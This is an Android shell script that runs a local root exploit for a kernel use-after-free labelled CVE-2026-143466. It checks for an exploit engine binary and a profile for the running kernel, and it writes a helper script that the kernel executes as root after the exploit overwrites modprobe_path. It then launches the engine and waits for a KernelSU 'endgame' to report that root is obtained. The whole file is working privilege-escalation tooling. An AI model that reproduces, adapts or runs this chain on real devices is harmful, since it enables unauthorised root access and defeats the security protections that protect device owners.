#!/system/bin/sh
# CVE-2026-143466 (IPV6_ADDRFORM stale pinet6 UAF) runner, executed through
# Shizuku shell (uid 2000).  The chain overwrites modprobe_path and the kernel
# runs mp143466 as root; that script runs the shared KernelSU endgame.
set -eu

D=$(cd "$(dirname "$0")" && pwd)
cd "$D"
export TMPDIR="$D"

log() { echo "$*"; }

log "[*] CVE-2026-143466 (IPV6_ADDRFORM stale pinet6 UAF)"
log "[*] uname=$(uname -r)"
log "[*] uid=$(id -u) ctx=$(cat /proc/self/attr/current 2>/dev/null || echo unknown)"

if [ ! -x "$D/143466_engine" ]; then
  log "FAIL=missing_binary"
  exit 1
fi
if [ ! -x "$D/endgame143466" ]; then
  log "FAIL=missing_endgame"
  exit 1
fi

REL="${CVE98260_RELEASE:-$(uname -r)}"
PROFILE=""
for f in "$D"/143466-profiles/*-cve143466-profile.json; do
  [ -f "$f" ] || continue
  R=$(grep -o '"release"[[:space:]]*:[[:space:]]*"[^"]*"' "$f" | head -n1 | sed 's/.*"\([^"]*\)"$/\1/')
  if [ "$R" = "$REL" ]; then PROFILE="$f"; break; fi
done
if [ -z "$PROFILE" ]; then
  log "FAIL=missing_profile ($REL)"
  exit 1
fi
log "[*] profile=$PROFILE"

# Root script the kernel runs through modprobe_path.  It must be self-contained:
# call_usermodehelper gives it a minimal environment.
MP="$D/mp143466"
cat > "$MP" <<'EOF'
#!/system/bin/sh
D=/data/local/tmp/weback/assets
LOG=/data/local/tmp/weback/endgame.log
{
  echo "[mp] uid=$(id -u) ctx=$(cat /proc/self/attr/current 2>/dev/null || echo unknown)"
  "$D/endgame143466" /data/local/tmp/weback/slide.txt
  echo "[mp] ENDGAME_RC=$?"
} > "$LOG" 2>&1
EOF
chmod 755 "$MP"

rm -f /data/local/tmp/weback/endgame.log /data/local/tmp/weback/slide.txt
LOG="$D/../run143466.log"
: > "$LOG"

MODPROBE=1 MODPROBE_PATH="$MP" SLIDE_OUT=/data/local/tmp/weback/slide.txt \
  SKIP_LATE=1 EXIT_ON_MISS=1 VMTRIG=1 \
  "$D/143466_engine" --profile "$PROFILE" 480 4060 >> "$LOG" 2>&1 &
pid=$!

i=0
while [ "$i" -lt 170 ]; do
  if [ -f /data/local/tmp/weback/endgame.log ] && grep -q 'ROOT DONE' /data/local/tmp/weback/endgame.log 2>/dev/null; then
    sync
    log "RUN_OK pid=$pid"
    exit 0
  fi
  if [ -f /data/local/tmp/weback/endgame.log ] && grep -q 'ENDGAME_RC=' /data/local/tmp/weback/endgame.log 2>/dev/null; then
    sync
    log "RUN_FAIL endgame_rc"
    exit 1
  fi
  if grep -q 'PARKED_FAIL' "$LOG" 2>/dev/null; then
    sync
    log "RUN_FAIL parked_fail"
    exit 1
  fi
  if grep -q 'EXIT_ON_MISS' "$LOG" 2>/dev/null; then
    sync
    log "RUN_FAIL oracle_miss"
    exit 1
  fi
  sleep 1
  i=$((i + 1))
done
log "RUN_TIMEOUT pid=$pid (attempt left alive; do not kill)"
exit 2
